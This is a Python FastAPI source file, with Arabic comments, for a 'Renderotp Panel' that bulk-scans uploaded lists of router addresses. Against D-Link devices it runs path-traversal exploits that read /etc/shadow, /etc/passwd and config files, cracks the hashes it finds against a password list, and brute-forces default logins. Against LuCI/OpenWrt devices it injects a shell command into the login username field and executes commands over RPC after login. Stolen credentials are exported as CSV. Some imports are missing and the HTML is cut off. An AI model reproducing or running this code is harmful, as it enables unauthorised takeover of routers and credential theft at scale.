import asyncio, base64, csv, io, json, os, re, tempfile, uuid, random
from datetime import datetime
from urllib.parse import urlparse

import requests, urllib3
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import httpx

from fastapi import FastAPI, UploadFile, File, Form, HTTPException
from fastapi.responses import HTMLResponse, StreamingResponse
from playwright.async_api import async_playwright

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

app = FastAPI(title="Renderotp Panel")

# ========== PERSISTENCE ==========
BASE_TMP = tempfile.gettempdir()
DLINK_STORE = os.path.join(BASE_TMP, "dlink_jobs.json")

def _load(p):
    if os.path.exists(p):
        try:
            with open(p, "r", encoding="utf-8") as f: return json.load(f)
        except Exception: pass
    return {}
def _save(p, d):
    try:
        with open(p, "w", encoding="utf-8") as f: json.dump(d, f, ensure_ascii=False)
    except Exception: pass

DLINK_JOBS = _load(DLINK_STORE)
def _save_dlink(): _save(DLINK_STORE, DLINK_JOBS)

# ========== D-LINK ENGINE ==========
DL_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"

COMMON_PASSWORDS = ["amittima", "Amit", "amit", "dlinkrouter", "DlinkRouter",
    "Admin", "admin", "password", "1234", "12345", "123456", "dlink", "dlink123",
    "dlinkadmin", "Dlink", "DlinkAdmin", "changeme", "passw0rd", "P@ssw0rd",
    "qwerty", "letmein", "welcome", "root", "toor", "dwr921", "DWR-921",
    "DWR921", "dwr-921", "admin123", "Admin123", "12345678", "1234567890",
"", "admin", "password", "123456", "admin123", "root", "toor",
    "dlink", "dlinkadmin", "dlink123", "Admin", "Admin123", "Dlink", "DlinkAdmin",
    "changeme", "passw0rd", "P@ssw0rd", "qwerty", "letmein", "welcome",
    "12345678", "1234567890", "123456789", "dwr-921", "DWR-921", "dwr921"]



def _try_crack_hash(h, htype):
    """يكسر هاش بكلمات المرور الشائعة — يدعم md5/sha1/sha256 و crypt."""
    if not h or not htype: return ""
    # Plain hashes (hex)
    if htype == "md5":
        for pwd in COMMON_PASSWORDS:
            if hashlib.md5(pwd.encode()).hexdigest() == h.lower(): return pwd
    elif htype == "sha1":
        for pwd in COMMON_PASSWORDS:
            if hashlib.sha1(pwd.encode()).hexdigest() == h.lower(): return pwd
    elif htype == "sha256":
        for pwd in COMMON_PASSWORDS:
            if hashlib.sha256(pwd.encode()).hexdigest() == h.lower(): return pwd
    # Crypt hashes (md5crypt $1$, sha256crypt $5$, sha512crypt $6$)
    elif htype in ("md5crypt", "sha256crypt", "sha512crypt"):
        try:
            for pwd in COMMON_PASSWORDS:
                if crypt.crypt(pwd, h) == h: return pwd
        except (ImportError, OSError, ValueError):
            pass
    return ""

def _dl_session(host, port, timeout=8):
    s = requests.Session()
    ad = HTTPAdapter(max_retries=Retry(total=1, connect=1, read=1, backoff_factor=0.3))
    s.mount("http://", ad); s.mount("https://", ad)
    s.headers.update({"User-Agent": DL_UA, "Accept": "*/*", "Connection": "close"})
    s.verify = False; s.timeout = timeout
    s.base = f"http://{host}:{port}" if port else f"http://{host}"
    return s

def _is_valid_password(val):
    if not val or len(val) < 3: return False
    v = val.lower()
    if any(v.endswith(x) for x in (".lan",".local",".home",".arpa",".internal",".localhost")): return False
    if "://" in v or v.startswith("www.") or v.startswith("http"): return False
    if re.fullmatch(r'[a-z0-9-]+\.(com|net|org|lan|local|home|arpa|internal|io|edu|gov)', v): return False
    if re.fullmatch(r'\d{1,3}(\.\d{1,3}){3}', v): return False
    return True

def _looks_masked(val):
    if not val: return True
    v = val.strip()
    if len(set(v)) <= 2 and len(v) >= 4: return True
    if any(w in v.lower() for w in ("hidden","mask","secret","****")): return True
    if set(v) <= set("*xX.-_"): return True
    return False

def _try_b64(val):
    try:
        if len(val) % 4 == 0 and re.fullmatch(r'[A-Za-z0-9+/=]+', val):
            dec = base64.b64decode(val).decode("utf-8","ignore")
            if dec and all(32 <= ord(c) < 127 for c in dec): return dec
    except Exception: pass
    return val

def _detect_hash(val):
    if not val: return ""
    v = val.strip()
    if re.fullmatch(r'\$1\$[A-Za-z0-9./]{1,8}\$[A-Za-z0-9./]{22}', v): return "md5crypt"
    if re.fullmatch(r'\$2[aby]\$\d\d\$[A-Za-z0-9./]{53}', v): return "bcrypt"
    if re.fullmatch(r'\$5\$[A-Za-z0-9./]+\$[A-Za-z0-9./]+', v): return "sha256crypt"
    if re.fullmatch(r'\$6\$[A-Za-z0-9./]+\$[A-Za-z0-9./]+', v): return "sha512crypt"
    if re.fullmatch(r'[a-fA-F0-9]{32}', v): return "md5"
    if re.fullmatch(r'[a-fA-F0-9]{40}', v): return "sha1"
    if re.fullmatch(r'[a-fA-F0-9]{64}', v): return "sha256"
    return ""

def _try_crack_md5(h):
    for pwd in COMMON_PASSWORDS:
        if hashlib.md5(pwd.encode()).hexdigest() == h.lower(): return pwd
    return ""



def _strings_from_binary(raw_bytes, min_len=4):
    """يستخرج السلاسل النصية القابلة للطباعة من ملف ثنائي."""
    try:
        if isinstance(raw_bytes, bytes):
            text = raw_bytes.decode("latin-1", "ignore")
        else:
            text = raw_bytes
        return re.findall(r'[ -~]{' + str(min_len) + r',}', text)
    except Exception:
        return []

def _extract_plaintext_password_from_binary(raw_bytes):
    """يبحث عن AdminPassword/Password/Passwd في النصوص المستخرجة من ملف ثنائي."""
    strings = _strings_from_binary(raw_bytes)
    if not strings:
        return {}
    joined = "\n".join(strings)
    # أنماط شائعة في csman: AdminPassword=xxx أو Password=xxx
    patterns = [
        r'(?:AdminPassword|AdminPass|sysAdminPassword|HTTPPassword|Password|Passwd|Pwd)[=:]\s*([^\s\r\n;\'"]{2,})',
        r'([A-Za-z0-9@#$%^&*_.-]{4,})\s*$',  # آخر سلسلة في الملف غالباً كلمة المرور
    ]
    for pat in patterns:
        m = re.search(pat, joined, re.I | re.M)
        if m:
            val = m.group(1).strip()
            if val and not _looks_masked(val) and _is_valid_password(val):
                return {"password": val, "field": "binary_strings"}
    # بحث عن "password" كسلسلة مستقلة يتبعها سلسلة أخرى
    for i, st in enumerate(strings):
        if st.lower() in ("password", "adminpassword", "passwd") and i + 1 < len(strings):
            cand = strings[i + 1].strip()
            if cand and _is_valid_password(cand) and not _looks_masked(cand):
                return {"password": cand, "field": "binary_strings_adjacent"}
    return {}


def _extract_config_fields(text):
    fields = {}
    for m in re.finditer(r'^\s*([A-Za-z_][A-Za-z0-9_]*)\s*[=:]\s*(.+?)\s*$', text, re.M):
        k, v = m.group(1), m.group(2).strip().strip('"\'')
        if v: fields[k] = v
    for m in re.finditer(r'<([A-Za-z_][A-Za-z0-9_]*)>([^<]+)</\1>', text):
        k, v = m.group(1), m.group(2).strip()
        if v: fields[k] = v
    for m in re.finditer(r'"([A-Za-z_][A-Za-z0-9_]*)"\s*:\s*"([^"]+)"', text):
        k, v = m.group(1), m.group(2)
        if v: fields[k] = v
    for m in re.finditer(r'^([A-Za-z_][A-Za-z0-9_]*)\t(.+?)$', text, re.M):
        k, v = m.group(1), m.group(2).strip()
        if v: fields[k] = v
    return fields

def _extract_creds_from_config(text):
    if not text or len(text) < 15: return {}
    head = text[:300]
    if re.search(r'<html|<head|<body|<!doctype|<script', head, re.I): return {}
    if re.search(r'404|not found|access denied', head[:200], re.I): return {}
    fields = _extract_config_fields(text)
    if not fields: return {}
    out = {}
    for k in ("AdminName","AdminUser","Username","UserName","HTTPUser"):
        if k in fields and not _looks_masked(fields[k]):
            out["username"] = fields[k]; break
    for k in ["AdminPassword","AdminPass","sysAdminPassword","HTTPPassword","Password","Passwd","AdminPwd"]:
        if k in fields:
            val = fields[k]
            if _looks_masked(val): continue
            decoded = _try_b64(val)
            out["password"] = decoded if decoded != val else val
            out["_field"] = k
            out["_b64"] = (decoded != val)
            break
    return out

def _verify_dl_login(host, port, timeout, user, pwd):
    if pwd is None: return False
    for path in ("/login.cgi","/cgi-bin/login.cgi","/login.htm"):
        try:
            s2 = _dl_session(host, port, timeout)
            r = s2.post(f"{s2.base}{path}",
                        data={"username": user, "password": pwd, "Submit": "Login"},
                        timeout=timeout, allow_redirects=True)
            if r.status_code in (200, 302):
                txt = (r.text or "").lower()
                if 'name="password"' not in txt and "login.cgi" not in txt and "invalid" not in txt:
                    return True
        except Exception: continue
    return False

def _analyze_leaked(res, fpath, txt, host, port, timeout):
    # Model/firmware files
    if fpath in ("/tmp/sysinfo/model", "/etc/version", "/etc/board.json", "/proc/version"):
        m = re.search(r'(DWR-[A-Za-z0-9-]+|DIR-[A-Za-z0-9-]+)', txt)
        if m and not res["model"]: res["model"] = m.group(1)
        m = re.search(r'([0-9]+\.[0-9]+\.[0-9]+[A-Za-z0-9.-]*)', txt)
        if m and not res["firmware"]: res["firmware"] = m.group(1)
        return
    # Shadow
    if fpath == "/etc/shadow":
        for m in re.finditer(r'^(\w+):(\$\d\$[^:]+):', txt, re.M):
            user, h = m.group(1), m.group(2)
            res["username"] = user
            res["hash"] = h
            res["hash_type"] = _detect_hash(h)
            cracked = _try_crack_hash(h, res["hash_type"])
            if cracked:
                res["password"] = cracked
                res["source"] = f"CVE-2018-10822 (shadow: {user}, CRACKED)"
            else:
                res["source"] = f"CVE-2018-10822 (shadow: {user}, hash uncracked)"
            return
    # Passwd — check for empty password or hash
    if fpath == "/etc/passwd":
        for m in re.finditer(r'^(root|admin):([^:]*):', txt, re.M):
            user, pwf = m.group(1), m.group(2)
            if not res["username"]: res["username"] = user
            if pwf == "":
                res["password"] = ""
                res["source"] = f"CVE-2018-10822 (passwd empty pw: {user})"
                res["vulnerable"] = True
            elif pwf == "x" or pwf == "*":
                # hash in /etc/shadow (modern systems) — لا شيء هنا
                pass
            elif pwf.startswith("$"):
                res["hash"] = pwf
                res["hash_type"] = _detect_hash(pwf)
                cracked = _try_crack_hash(pwf, res["hash_type"])
                if cracked:
                    res["password"] = cracked
                    res["source"] = f"CVE-2018-10822 (passwd {user}, CRACKED)"
                else:
                    res["source"] = f"CVE-2018-10822 (passwd {user}, hash uncracked)"
            elif pwf and not pwf.startswith("!"):
                # كلمة مرور نصية مباشرة (نادر لكن بعض الفيرموير)
                res["password"] = pwf
                res["source"] = f"CVE-2018-10822 (passwd {user}, plaintext)"
                res["vulnerable"] = True
            return
    # Config — try to extract
    creds = _extract_creds_from_config(txt)
    if creds.get("password") is not None:
        user_guess = creds.get("username", "admin")
        pwd_guess = creds["password"]
        verified = _verify_dl_login(host, port, timeout, user_guess, pwd_guess)
        res["username"] = user_guess
        res["password"] = pwd_guess
        tag = "[verified]" if verified else "[UNVERIFIED]"
        res["source"] = f"CVE-2018-10822 ({fpath} -> {creds.get('_field','?')}) {tag}"
        if verified: res["vulnerable"] = True
        else: res["reason"] = f"Password found but login failed"
        return
    # Hash in config
    for m in re.finditer(r'[\'"]?([\$][1256][\$][^\'"\s]+)[\'"]?', txt):
        h = m.group(1)
        res["hash"] = h; res["hash_type"] = _detect_hash(h)
        cracked = _try_crack_hash(h, res["hash_type"])
        if cracked:
            res["password"] = cracked
            res["source"] = f"CVE-2018-10822 ({fpath}, CRACKED)"
        else:
            res["source"] = f"CVE-2018-10822 ({fpath}, hash uncracked)"
        return
    # Plain MD5
    for m in re.finditer(r'(?:password|passwd|pass)\s*[:=]\s*[\'"]?([a-fA-F0-9]{32})[\'"]?', txt, re.I):
        h = m.group(1)
        res["hash"] = h; res["hash_type"] = "md5"
        cracked = _try_crack_md5(h)
        if cracked:
            res["password"] = cracked
            res["source"] = f"CVE-2018-10822 (md5 cracked: {fpath})"
        else:
            res["source"] = f"CVE-2018-10822 (md5 hash: {fpath})"
        return

def _scan_target(host, port, timeout=8):
    res = {"target": f"{host}:{port}" if port else host,
           "model":"", "firmware":"", "serial":"",
           "username":"", "password":"", "hash":"", "hash_type":"",
           "source":"", "vulnerable":False, "reason":"", "leaks":{}}
    s = _dl_session(host, port, timeout)
    base = s.base

    # Fingerprint
    try:
        r = s.get(f"{base}/devinfo?area=notice|net|version", timeout=timeout)
        if r.status_code == 200 and r.text:
            for key, field in [("ModelName","model"),("Model","model"),
                               ("FirmwareVersion","firmware"),("Version","firmware"),
                               ("SerialNumber","serial")]:
                m = re.search(rf'"{key}"\s*:\s*"([^"]+)"', r.text)
                if m: res[field] = m.group(1)
            if not res["model"]:
                m = re.search(r'(DWR-[A-Za-z0-9-]+|DIR-[A-Za-z0-9-]+)', r.text)
                if m: res["model"] = m.group(1)
    except Exception: pass

    # Path traversal — try many files, DO NOT break on first success
    traversal_paths = ["/tmp/XXX/0","/tmp/csman/0","/tmp/config/0","/var/config/0",
                       "/etc/passwd","/etc/shadow","/etc/version","/etc/board.json",
                       "/tmp/var/config/csman/0","/etc/csman/0","/tmp/sysinfo/model","/proc/version"]
    prefixes = ["/uir//","/uir/..//","/uir/../"]
    traversal_ok = False; files_read = 0
    for fpath in traversal_paths:
        for prefix in prefixes:
            try:
                r = s.get(f"{base}{prefix}{fpath.lstrip('/')}", timeout=timeout)
                if r.status_code != 200 or not r.content or len(r.content) < 10: continue
                raw = r.content
                # رفض HTML
                head = raw[:500].decode("latin-1", "ignore").lower()
                if re.search(r'<html|<head|<body|<!doctype|<script', head): continue
                traversal_ok = True; files_read += 1
                # تخزين أول 250 حرفاً من النص المستخرج
                strings_preview = _strings_from_binary(raw)[:5]
                res["leaks"][fpath] = " | ".join(strings_preview)[:250]

                # ✅ معالجة الملفات الثنائية (config) أولاً — كلمة المرور نص صريح
                if "/tmp/" in fpath or "config" in fpath:
                    bin_creds = _extract_plaintext_password_from_binary(raw)
                    if bin_creds.get("password"):
                        user = res["username"] or "admin"
                        pwd = bin_creds["password"]
                        verified = _verify_dl_login(host, port, timeout, user, pwd)
                        res["username"] = user; res["password"] = pwd
                        res["source"] = f"CVE-2018-10824 ({fpath} -> {bin_creds.get('field','binary')})" + (" [verified]" if verified else " [UNVERIFIED]")
                        if verified: res["vulnerable"] = True
                        else: res["reason"] = "Plaintext password extracted from binary but login failed"
                        break

                # معالجة الملفات النصية العادية (passwd/shadow/version)
                txt = raw.decode("latin-1", "ignore")
                _analyze_leaked(res, fpath, txt, host, port, timeout)
                break
            except Exception: continue

    if traversal_ok:
        if not res["source"]: res["source"] = f"CVE-2018-10822 (traversal: {files_read} files read)"
        res["vulnerable"] = True

    # Default creds
    if not res["password"] and not res["hash"]:
        for pwd in ("","admin","Admin","password","dlink","123456"):
            try:
                s2 = _dl_session(host, port, timeout)
                r = s2.post(f"{s2.base}/login.cgi", data={"username":"admin","password":pwd},
                            timeout=timeout, allow_redirects=True)
                if r.status_code in (200, 302) and _verify_dl_login(s2, s2.base, timeout):
                    res["username"]="admin"; res["password"]=pwd
                    res["source"] = (res["source"]+" + default creds") if res["source"] else "default creds (verified)"
                    res["vulnerable"]=True; break
            except Exception: continue

    # EXCU_SHELL
    if not res["vulnerable"]:
        try:
            r = s.get(f"{base}/EXCU_SHELL", timeout=timeout)
            if r.status_code == 200 and "uid=" in r.text:
                res["vulnerable"]=True; res["source"]="CVE-2018-19300 (EXCU_SHELL)"
        except Exception: pass

    # DWR-M921
    if not res["vulnerable"] and ("M921" in res.get("model","") or not res["model"]):
        try:
            r = s.post(f"{base}/boafrm/formLtefotaUpgradeQuectel",
                       data={"fota_url":"http://127.0.0.1;id;"}, timeout=timeout)
            if r.status_code == 200 and "uid=" in r.text:
                res["vulnerable"]=True; res["source"]="CVE-2026-2168"
        except Exception: pass

    # Reason
    if not res["vulnerable"]:
        res["reason"] = "No known vulnerability matched"
    elif res["password"]:
        res["reason"] = "Password found" + (" (cracked)" if res["hash"] else " (plaintext)")
    elif res["hash"]:
        res["reason"] = f"Hash only ({res['hash_type']}) — not in common list. Use hashcat/john offline: hash={res['hash'][:40]}..."
    elif res["vulnerable"] and not (res["password"] or res["hash"]):
        res["reason"] = f"Traversal works ({files_read} files) but no creds extracted — files: {list(res['leaks'].keys())}"
    return res


# ========== LUCI ENGINE ==========
LUCI_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"

def _luci_session(host, port, timeout=8):
    s = requests.Session()
    ad = HTTPAdapter(max_retries=Retry(total=1, connect=1, read=1, backoff_factor=0.3))
    s.mount("http://", ad); s.mount("https://", ad)
    s.headers.update({"User-Agent": LUCI_UA, "Accept": "*/*", "Connection": "close"})
    s.verify = False
    s.timeout = timeout
    s.base = f"http://{host}:{port}" if port else f"http://{host}"
    return s

def _luci_detect(s, timeout):
    """يتحقق هل الهدف يعرض واجهة LuCI."""
    try:
        r = s.get(f"{s.base}/cgi-bin/luci", timeout=timeout, allow_redirects=False)
        if r.status_code in (200, 302, 403):
            txt = (r.text or "") + (r.headers.get("Location","") or "")
            if "luci" in txt.lower() or "sysauth" in (r.headers.get("Set-Cookie","") or "").lower():
                return True
            # بعض الأجهزة تعيد 200 مع صفحة HTML فيها LuCI
            if r.status_code == 200 and ("luci" in r.text.lower() or "openwrt" in r.text.lower()):
                return True
    except Exception:
        pass
    return False

def _luci_get_model(s, timeout):
    """يحاول استخراج الموديل/الفيرموير بدون مصادقة من صفحة تسجيل الدخول."""
    info = {"model": "", "firmware": ""}
    try:
        r = s.get(f"{s.base}/cgi-bin/luci", timeout=timeout)
        txt = r.text or ""
        m = re.search(r'(GL-[A-Z0-9-]+|GL\.iNet [A-Z0-9-]+|OpenWrt|Lantronix [A-Z0-9-]+|Cudy [A-Z0-9-]+|Xiaomi [A-Za-z0-9 ]+)', txt, re.I)
        if m: info["model"] = m.group(1).strip()
        m = re.search(r'OpenWrt\s+([0-9.]+)', txt, re.I)
        if m: info["firmware"] = "OpenWrt " + m.group(1)
        m = re.search(r'firmware[^0-9]{0,20}([0-9]+\.[0-9]+\.[0-9]+)', txt, re.I)
        if m and not info["firmware"]: info["firmware"] = m.group(1)
    except Exception:
        pass
    return info

def _luci_try_default_creds(s, timeout):
    """يجرّب بيانات الدخول الافتراضية الشائعة في LuCI."""
    pairs = [("root",""),("root","admin"),("admin","admin"),("admin",""),("root","password"),("root","root"),("admin","password")]
    for u, pw in pairs:
        try:
            r = s.post(f"{s.base}/cgi-bin/luci", data={"luci_username":u,"luci_password":pw}, timeout=timeout, allow_redirects=False)
            sc = r.headers.get("Set-Cookie","") or ""
            if "sysauth" in sc.lower() or r.status_code in (200,302):
                # تحقق إضافي: هل الكوكي فعلاً صالح؟
                if "sysauth" in sc.lower():
                    return u, pw
        except Exception:
            continue
    return None, None

def _luci_cve_2025_67038(s, timeout):
    """CVE-2025-67038: حقن أوامر عبر username في /cgi-bin/luci/rpc/auth (بدون مصادقة)."""
    marker = "/www/luci_leak_" + uuid.uuid4().hex[:6] + ".txt"
    # أمر يكتب /etc/shadow و /etc/passwd و /tmp/sysinfo/model إلى ملف قابل للقراءة
    cmd = f"cat /etc/shadow /etc/passwd /tmp/sysinfo/model /etc/board.json 2>/dev/null > {marker}"
    payload_username = f";{cmd};"
    try:
        r = s.post(f"{s.base}/cgi-bin/luci/rpc/auth",
                   json={"id":1,"method":"login","params":[payload_username, "x"]},
                   timeout=timeout, headers={"Content-Type":"application/json"})
        # جلب الملف المكتوب
        r2 = s.get(f"{s.base}{marker}", timeout=timeout)
        if r2.status_code == 200 and r2.text and len(r2.text) > 10:
            return True, r2.text, marker
    except Exception:
        pass
    return False, "", marker

def _luci_post_auth_exec(s, timeout, token, cmd):
    """بعد المصادقة: تنفيذ أمر عبر JSON-RPC sys.exec."""
    try:
        r = s.post(f"{s.base}/cgi-bin/luci/rpc/sys",
                   json={"id":1,"method":"exec","params":[cmd]},
                   timeout=timeout,
                   headers={"Content-Type":"application/json","Cookie":f"sysauth={token}"})
        if r.status_code == 200:
            try:
                j = r.json()
                return j.get("result") or j.get("result") or ""
            except Exception:
                return r.text[:500]
    except Exception:
        pass
    return ""

def _luci_extract_secrets(raw):
    """يستخرج اسم المستخدم وكلمة المرور من shadow/passwd/config."""
    out = {"username": "", "password": "", "shadow": "", "passwd": ""}
    # كلمة مرور نصية صريحة (بعض الأجهزة تخزنها في config)
    m = re.search(r'(?:password|passwd|luci_password|sysauth)[^A-Za-z0-9]{0,10}([A-Za-z0-9@#$%^&*_.!-]{3,})', raw, re.I)
    if m: out["password"] = m.group(1)
    # اسم المستخدم من passwd
    m = re.search(r'^(root|admin|user)[^:]*:', raw, re.M)
    if m: out["username"] = m.group(1)
    # hash من shadow
    m = re.search(r'^(root|admin):(\$[0-9a-z]+\$[^:]+):', raw, re.M)
    if m:
        out["username"] = out["username"] or m.group(1)
        out["shadow"] = m.group(2)
    return out

def _luci_scan(host, port, timeout=8):
    res = {"target": f"{host}:{port}" if port else host, "model":"", "firmware":"",
           "username":"", "password":"", "source":"", "vulnerable":False, "reason":""}
    s = _luci_session(host, port, timeout)

    # 1) كشف LuCI
    if not _luci_detect(s, timeout):
        res["reason"] = "Not a LuCI interface"
        return res

    # 2) معلومات أولية
    info = _luci_get_model(s, timeout)
    res["model"] = info["model"]; res["firmware"] = info["firmware"]

    # 3) CVE-2025-67038 (بدون مصادقة) — الأولوية الأولى
    ok, leak, marker = _luci_cve_2025_67038(s, timeout)
    if ok:
        res["vulnerable"] = True
        res["source"] = "CVE-2025-67038 (unauth RCE via rpc/auth)"
        sec = _luci_extract_secrets(leak)
        res["username"] = sec["username"] or "root"
        if sec["password"]: res["password"] = sec["password"]
        # محاولة استخراج الموديل من board.json
        m = re.search(r'"model"\s*:\s*"([^"]+)"', leak)
        if m and not res["model"]: res["model"] = m.group(1)
        m = re.search(r'"release"\s*:\s*\{[^}]*"version"\s*:\s*"([^"]+)"', leak)
        if m and not res["firmware"]: res["firmware"] = "OpenWrt " + m.group(1)
        return res

    # 4) بيانات دخول افتراضية
    u, pw = _luci_try_default_creds(s, timeout)
    if u is not None:
        res["vulnerable"] = True
        res["username"] = u; res["password"] = pw
        res["source"] = "default credentials"
        # بعد المصادقة: محاولة قراءة ملفات عبر JSON-RPC
        token = ""
        try:
            # استخراج sysauth من الكوكي عبر إعادة طلب
            r = s.post(f"{s.base}/cgi-bin/luci", data={"luci_username":u,"luci_password":pw}, timeout=timeout)
            for c in s.cookies:
                if "sysauth" in c.name.lower(): token = c.value; break
        except Exception:
            pass
        if token:
            raw = _luci_post_auth_exec(s, timeout, token, "cat /etc/shadow /etc/passwd /etc/config/luci 2>/dev/null")
            if raw:
                sec = _luci_extract_secrets(raw)
                if sec["password"]: res["password"] = sec["password"]
                if sec["shadow"]: res["reason"] = "shadow hash captured"
            # قراءة الموديل عبر RPC
            mdl = _luci_post_auth_exec(s, timeout, token, "cat /tmp/sysinfo/model 2>/dev/null; cat /etc/board.json 2>/dev/null")
            if mdl:
                m = re.search(r'"model"\s*:\s*"([^"]+)"', mdl)
                if m and not res["model"]: res["model"] = m.group(1)
                m = re.search(r'(GL-[A-Z0-9-]+|OpenWrt|Lantronix [A-Z0-9-]+)', mdl)
                if m and not res["model"]: res["model"] = m.group(1)
        return res

    # 5) CVE-2019-12272 (يتطلب مصادقة) — لا يمكن بدون بيانات دخول
    res["reason"] = "LuCI detected but no vulnerability matched (need valid creds for CVE-2019-12272)"
    return res

# ========== ROUTES ==========
@app.post("/start-dlink")
async def start_dlink(file: UploadFile = File(...), timeout: int = Form(8)):
    raw = await file.read()
    lines = [ln.strip() for ln in raw.decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    targets = []
    for ln in lines:
        if ":" in ln:
            h, p = ln.rsplit(":", 1)
            try: targets.append((h.strip(), int(p)))
            except ValueError: targets.append((ln, None))
        else:
            targets.append((ln, None))
    if not targets: raise HTTPException(400, "الملف فارغ")
    job_id = str(uuid.uuid4())[:8]
    DLINK_JOBS[job_id] = {
        "status": "running", "total": len(targets), "done": 0,
        "results": [], "success_count": 0,
        "created_at": datetime.utcnow().isoformat(),
    }
    _save_dlink()
    asyncio.create_task(run_dlink_job(job_id, targets, timeout))
    return {"job_id": job_id, "total": len(targets)}

@app.get("/status-dlink/{job_id}")
async def status_dlink(job_id: str):
    if job_id not in DLINK_JOBS: raise HTTPException(404)
    return DLINK_JOBS[job_id]

@app.get("/dlink-jobs")
async def dlink_jobs():
    items = [{"job_id": k, "status": v.get("status",""), "total": v.get("total",0),
              "done": v.get("done",0), "success_count": v.get("success_count",0),
              "created_at": v.get("created_at","")} for k,v in DLINK_JOBS.items()]
    items.sort(key=lambda x: x.get("created_at",""), reverse=True)
    return {"jobs": items}

@app.get("/download-dlink/{job_id}")
async def download_dlink(job_id: str):
    job = DLINK_JOBS.get(job_id)
    if not job: raise HTTPException(404)
    buf = io.StringIO(); w = csv.writer(buf)
    w.writerow(["Target","Model","Firmware","Serial","Username","Password","Hash","HashType","Source","Reason"])
    n = 0
    for r in job["results"]:
        if r.get("vulnerable"):
            w.writerow([r.get("target",""), r.get("model",""), r.get("firmware",""), r.get("serial",""),
                        r.get("username",""), r.get("password",""), r.get("hash",""), r.get("hash_type",""), r.get("source",""), r.get("reason","")]); n += 1
    if n == 0: raise HTTPException(400, "لا توجد نتائج ناجحة")
    buf.seek(0)
    return StreamingResponse(iter([buf.getvalue()]), media_type="text/csv",
                             headers={"Content-Disposition": f'attachment; filename="dlink_success_{job_id}.csv"'})

async def run_dlink_job(job_id, targets, timeout):
    job = DLINK_JOBS[job_id]
    sem = asyncio.Semaphore(8)
    async def one(item):
        async with sem:
            host, port = item
            res = await asyncio.to_thread(_scan_target, host, port, timeout)
            job["results"].append(res)
            job["done"] += 1
            if res.get("vulnerable"):
                job["success_count"] = job.get("success_count", 0) + 1
            _save_dlink()
    try:
        await asyncio.gather(*[one(t) for t in targets])
        job["status"] = "completed"
    except Exception as e:
        job["status"] = "error"; job["error"] = str(e)[:200]
    _save_dlink()

# ========== HTML (مع إضافة تبويب D-Link) ==========
INDEX_HTML = """<!DOCTYPE html>
<html dir="rtl" lang="ar"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Renderotp | لوحة التحكم</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700&display=swap" rel="stylesheet">
<style>
:root{--bg:#0b0f19;--card:rgba(17,24,39,.7);--border:rgba(255,255,255,.08);--text:#f3f4f6;--muted:#9ca3af;--blue:#0ea5e9;--purple:#8b5cf6;--green:#10b981;--red:#ef4444}
*{box-sizing:border-box}body{font-family:'Cairo',sans-serif;background-color:var(--bg);background-image:radial-gradient(circle at 15% 50%,rgba(14,165,233,.08),transparent 25%),radial-gradient(circle at 85% 30%,rgba(139,92,246,.08),transparent 25%);color:var(--text);margin:0;padding:20px;display:flex;justify-content:center;min-height:100vh}
.container{width:100%;max-width:1100px}.header{text-align:center;margin-bottom:30px}.header h1{font-size:28px;margin:0;background:linear-gradient(to right,var(--blue),var(--purple));-webkit-background-clip:text;-webkit-text-fill-color:transparent}.header p{color:var(--muted);font-size:14px;margin-top:5px}
.tabs{display:flex;gap:10px;margin-bottom:20px;overflow-x:auto;padding-bottom:5px}.tab-btn{background:var(--card);border:1px solid var(--border);color:var(--muted);padding:12px 24px;border-radius:12px;cursor:pointer;font-family:inherit;font-weight:600;font-size:15px;white-space:nowrap;flex:1;transition:.3s}
.tab-btn.active{background:rgba(14,165,233,.15);border-color:var(--blue);color:var(--blue)}.tab-btn.dlink.active{background:rgba(239,68,68,.15);border-color:var(--red);color:#f87171}
.card{background:var(--card);backdrop-filter:blur(12px);border:1px solid var(--border);border-radius:16px;padding:24px;margin-bottom:20px;display:none}.card.active{display:block}
h2{font-size:18px;margin-top:0;margin-bottom:20px}label{display:block;margin-bottom:8px;color:var(--muted);font-size:13px;font-weight:600}
input,button,textarea{font-family:inherit}input[type=text],input[type=number],input[type=password],input[type=file],textarea{width:100%;padding:12px;margin-bottom:16px;background:rgba(0,0,0,.3);border:1px solid var(--border);border-radius:10px;color:var(--text);font-size:14px}
.grid-3{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:15px}.grid-2{display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:15px}
.btn{width:100%;padding:14px;border:none;border-radius:10px;font-weight:700;font-size:16px;cursor:pointer;transition:.2s}.btn:disabled{opacity:.6;cursor:not-allowed}
.btn-blue{background:linear-gradient(135deg,#0ea5e9,#2563eb);color:#fff}.btn-purple{background:linear-gradient(135deg,#8b5cf6,#6d28d9);color:#fff}.btn-green{background:linear-gradient(135deg,#10b981,#059669);color:#fff}.btn-red{background:linear-gradient(135deg,#ef4444,#b91c1c);color:#fff}
.status-box{padding:15px;background:rgba(0,0,0,.4);border-radius:10px;margin-top:15px;font-size:14px;display:none;border-right:4px solid var(--blue)}
.progress-wrap{height:6px;background:rgba(255,255,255,.1);border-radius:3px;margin:15px 0;overflow:hidden}.progress-bar{height:100%;width:0;background:var(--blue);transition:.3s}.progress-bar.green{background:var(--green)}.progress-bar.red{background:var(--red)}
.table-container{max-height:400px;overflow-y:auto;margin-top:15px;border-radius:10px;border:1px solid var(--border)}table{width:100%;border-collapse:collapse;text-align:right;font-size:13px}th{background:rgba(0,0,0,.4);padding:12px;color:var(--muted);position:sticky;top:0}td{padding:10px;border-bottom:1px solid var(--border)}
.badge{padding:4px 10px;border-radius:20px;font-size:11px;font-weight:700}.badge-success{background:rgba(16,185,129,.2);color:#34d399}.badge-fail{background:rgba(239,68,68,.2);color:#f87171}
.download-link{display:none;margin-top:15px;text-align:center;text-decoration:none;color:#fff;padding:10px;background:rgba(16,185,129,.2);border:1px solid var(--green);border-radius:8px;font-size:14px;font-weight:600}
</style></head><body><div class="container">
<div class="header"><h1>⚡ Renderotp Dashboard</h1><p>منصة الأتمتة والتحكم المتقدمة</p></div>
<div class="tabs">
<button class="tab-btn active" onclick="switchTab('tab-casino',this)">🎰 تسجيل المواقع</button>
